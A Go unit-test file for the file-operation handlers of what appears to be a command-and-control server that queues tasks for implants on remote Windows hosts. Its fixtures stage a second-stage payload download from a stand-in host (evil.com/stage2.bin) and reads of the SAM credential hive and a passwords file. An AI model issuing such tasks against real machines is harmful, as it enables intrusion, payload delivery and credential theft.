package server

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/google/uuid"
	"github.com/gorilla/websocket"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/r0si/zshell/internal/config"
	"github.com/r0si/zshell/internal/db"
	"github.com/r0si/zshell/internal/testutil"
	"gorm.io/gorm"
)

// newTestFileServer creates a minimal Server suitable for file handler tests.
func newTestFileServer(t *testing.T, database *gorm.DB) *Server {
	t.Helper()
	cfg := config.DefaultConfig()
	cfg.Server.BeaconKey = strings.Repeat("ab", 32) // 64 hex chars = 32 bytes
	return &Server{
		db:                    database,
		cfg:                   cfg,
		fileChains:            newFileChainState(),
		wsClients:             make(map[*websocket.Conn]*wsClientConn),
		agentPendingTasks:     make(map[string]int),
		ctx:                   context.Background(),
		metrics:               &MetricsCollector{TasksTotal: prometheus.NewCounter(prometheus.CounterOpts{})},
		screenMonitorImplants: make(map[string]time.Time),
	}
}

// seedImplant inserts a minimal db.Implant row and returns it.
func seedImplant(t *testing.T, database *gorm.DB) db.Implant {
	t.Helper()
	agent := db.Implant{
		ID:       uuid.New().String(),
		Hostname: "TEST-HOST",
		Username: "testuser",
		OS:       "windows",
		Arch:     "amd64",
		IP:       "10.0.0.1",
	}
	if err := database.Create(&agent).Error; err != nil {
		t.Fatalf("seed implant: %v", err)
	}
	return agent
}

// newFormContext creates a recorder + gin context with a form-encoded body.
// Sets user_role=operator so requireOperator passes.
func newFormContext(method, urlPath string, form *url.Values) (*httptest.ResponseRecorder, *gin.Context) {
	w := httptest.NewRecorder()
	c, _ := gin.CreateTestContext(w)
	var req *http.Request
	if form != nil {
		req, _ = http.NewRequest(method, urlPath, strings.NewReader(form.Encode()))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	} else {
		req, _ = http.NewRequest(method, urlPath, nil)
	}
	c.Request = req
	c.Set("user_role", "admin")
	return w, c
}

func assertStatus(t *testing.T, w *httptest.ResponseRecorder, want int) {
	t.Helper()
	if w.Code != want {
		t.Fatalf("status: want %d, got %d; body=%s", want, w.Code, w.Body.String())
	}
}

// assertSuccessJSON decodes a success response into its data payload. Every
// JSON 200 body is {"success": true, "data": ...} (respond wraps once), so the
// payload map is what handler assertions are about.
func assertSuccessJSON(t *testing.T, w *httptest.ResponseRecorder) map[string]any {
	t.Helper()
	var env struct {
		Success bool           `json:"success"`
		Data    map[string]any `json:"data"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &env); err != nil {
		t.Fatalf("invalid json: %v; body=%s", err, w.Body.String())
	}
	if !env.Success {
		t.Fatalf("expected success=true, got %s", w.Body.String())
	}
	return env.Data
}

// ---------------------------------------------------------------------------
// TestHandleListDir
// ---------------------------------------------------------------------------

func TestHandleListDir(t *testing.T) {
	gin.SetMode(gin.TestMode)
	database := newContractDB(t)
	srv := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("missing agent returns error", func(t *testing.T) {
		w, c := newFormContext(http.MethodPost, "/", nil)
		c.Params = gin.Params{{Key: "id", Value: "nonexistent"}}
		srv.handleListDir(c)
		assertStatus(t, w, http.StatusNotFound)
	})

	t.Run("empty path defaults to C:\\", func(t *testing.T) {
		w, c := newFormContext(http.MethodPost, "/", nil)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleListDir(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
	})

	t.Run("custom path creates task", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `D:\Users\Public`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleListDir(c)
		assertStatus(t, w, http.StatusOK)
		m := assertSuccessJSON(t, w)
		if _, ok := m["task_id"]; !ok {
			t.Fatalf("missing task_id: %s", w.Body.String())
		}
	})
}

// ---------------------------------------------------------------------------
// TestHandleFileDelete
// ---------------------------------------------------------------------------

func TestHandleFileDelete(t *testing.T) {
	gin.SetMode(gin.TestMode)
	database := newContractDB(t)
	srv := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("missing agent returns error", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\temp\file.txt`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: "nonexistent"}}
		srv.handleFileDelete(c)
		assertStatus(t, w, http.StatusNotFound)
	})

	t.Run("empty path returns 400", func(t *testing.T) {
		w, c := newFormContext(http.MethodPost, "/", nil)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileDelete(c)
		assertStatus(t, w, http.StatusBadRequest)
	})

	t.Run("valid request creates delete task", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\temp\secret.txt`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileDelete(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
	})
}

// ---------------------------------------------------------------------------
// TestHandleFileMkdir / TestHandleFileRename
// ---------------------------------------------------------------------------

func TestHandleFileMkdir(t *testing.T) {
	gin.SetMode(gin.TestMode)
	database := newContractDB(t)
	srv := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("empty path returns 400", func(t *testing.T) {
		w, c := newFormContext(http.MethodPost, "/", nil)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileMkdir(c)
		assertStatus(t, w, http.StatusBadRequest)
	})

	t.Run("valid request creates mkdir task", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\temp\newdir`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileMkdir(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
		var task db.Task
		if err := database.Where("agent_id = ? AND type = ?", agent.ID, "mkdir").First(&task).Error; err != nil {
			t.Fatalf("mkdir task not persisted: %v", err)
		}
		if task.Command != `C:\temp\newdir` {
			t.Fatalf("command = %q, want dir path", task.Command)
		}
	})
}

func TestHandleFileRename(t *testing.T) {
	gin.SetMode(gin.TestMode)
	database := newContractDB(t)
	srv := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("missing dest returns 400", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\temp\old.txt`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileRename(c)
		assertStatus(t, w, http.StatusBadRequest)
	})

	t.Run("destination alias accepted", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\temp\old.txt`)
		form.Set("destination", `C:\temp\new.txt`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileRename(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
	})

	t.Run("valid request creates rename task with src and dst", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\temp\a.txt`)
		form.Set("dest", `C:\temp\b.txt`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileRename(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
		var task db.Task
		if err := database.Where("agent_id = ? AND type = ?", agent.ID, "rename").Order("id DESC").First(&task).Error; err != nil {
			t.Fatalf("rename task not persisted: %v", err)
		}
		if task.Command != `C:\temp\a.txt` || task.Data != `C:\temp\b.txt` {
			t.Fatalf("command/data = %q/%q, want src/dst", task.Command, task.Data)
		}
	})
}

// ---------------------------------------------------------------------------
// TestHandleFileRead
// ---------------------------------------------------------------------------

func TestHandleFileRead(t *testing.T) {
	gin.SetMode(gin.TestMode)
	database := newContractDB(t)
	srv := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("missing agent returns error", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\Windows\System32\config\SAM`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: "nonexistent"}}
		srv.handleFileRead(c)
		assertStatus(t, w, http.StatusNotFound)
	})

	t.Run("empty path returns 400", func(t *testing.T) {
		w, c := newFormContext(http.MethodPost, "/", nil)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileRead(c)
		assertStatus(t, w, http.StatusBadRequest)
	})

	t.Run("valid request creates read task", func(t *testing.T) {
		form := url.Values{}
		form.Set("path", `C:\Users\admin\passwords.txt`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleFileRead(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
	})
}

// ---------------------------------------------------------------------------
// TestHandleDownload
// ---------------------------------------------------------------------------

func TestHandleDownload(t *testing.T) {
	gin.SetMode(gin.TestMode)
	database := newContractDB(t)
	srv := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("missing agent returns error", func(t *testing.T) {
		form := url.Values{}
		form.Set("url", "https://evil.com/stage2.bin")
		form.Set("path", `C:\temp\stage2.bin`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: "nonexistent"}}
		srv.handleDownload(c)
		assertStatus(t, w, http.StatusNotFound)
	})

	t.Run("empty url/path returns 400", func(t *testing.T) {
		form := url.Values{}
		form.Set("url", "https://evil.com/stage2.bin")
		// path omitted
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleDownload(c)
		assertStatus(t, w, http.StatusBadRequest)
	})

	t.Run("valid request creates download task", func(t *testing.T) {
		form := url.Values{}
		form.Set("url", "https://evil.com/stage2.bin")
		form.Set("path", `C:\temp\stage2.bin`)
		w, c := newFormContext(http.MethodPost, "/", &form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		srv.handleDownload(c)
		assertStatus(t, w, http.StatusOK)
		assertSuccessJSON(t, w)
	})
}

func TestHandleFileChmod(t *testing.T) {
	database := testutil.SetupTestDB(t)
	s := newTestFileServer(t, database)
	agent := seedImplant(t, database)

	t.Run("missing args rejected", func(t *testing.T) {
		w, c := newFormContext(http.MethodPost, "/agents/"+agent.ID+"/files/chmod", &url.Values{"path": {"C:\\x"}})
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		s.handleFileChmod(c)
		assertStatus(t, w, http.StatusBadRequest)
	})

	t.Run("valid request queues chmod task", func(t *testing.T) {
		form := &url.Values{"path": {"C:\\x.txt"}, "mode": {"644"}}
		w, c := newFormContext(http.MethodPost, "/agents/"+agent.ID+"/files/chmod", form)
		c.Params = gin.Params{{Key: "id", Value: agent.ID}}
		s.handleFileChmod(c)
		m := assertSuccessJSON(t, w)
		id, ok := m["task_id"].(float64)
		if !ok || id == 0 {
			t.Fatalf("expected task_id, got %s", w.Body.String())
		}
		var task db.Task
		if err := database.First(&task, uint(id)).Error; err != nil {
			t.Fatalf("task row missing: %v", err)
		}
		if task.Type != "chmod" || task.Command != "C:\\x.txt" || task.Data != "644" {
			t.Errorf("bad task row: %+v", task)
		}
	})
}
